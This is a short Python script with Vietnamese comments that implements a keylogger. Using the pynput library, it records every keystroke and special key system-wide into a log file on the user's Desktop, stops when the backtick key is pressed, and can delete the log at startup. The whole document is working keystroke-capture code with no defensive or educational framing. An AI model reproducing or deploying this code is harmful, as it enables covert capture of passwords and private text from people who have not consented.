from pynput import keyboard
import os
import sys

# Đường dẫn file log (tương đương với ~/Desktop/file.log trên Linux)
log_file = os.path.join(os.path.expanduser("~"), "Desktop", "file.log")

# Phím để dừng keylogger (tương đương với ` trên Linux)
cancel_key = '`'

# Cho phép xóa file log khi khởi động nếu cần
if os.environ.get('pylogger_clean', None) is not None:
    try:
        os.remove(log_file)
    except EnvironmentError:
        # File không tồn tại hoặc không có quyền
        pass

def on_press(key):
    try:
        # Khi nhấn phím thông thường
        with open(log_file, 'a') as f:
            f.write('{}\n'.format(key.char))
    except AttributeError:
        # Khi nhấn phím đặc biệt (Shift, Ctrl, v.v.)
        with open(log_file, 'a') as f:
            f.write('{}\n'.format(key.name))
    
    # Kiểm tra phím hủy
    try:
        if key.char == cancel_key:
            return False  # Dừng listener
    except AttributeError:
        pass

# Bắt đầu listener
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()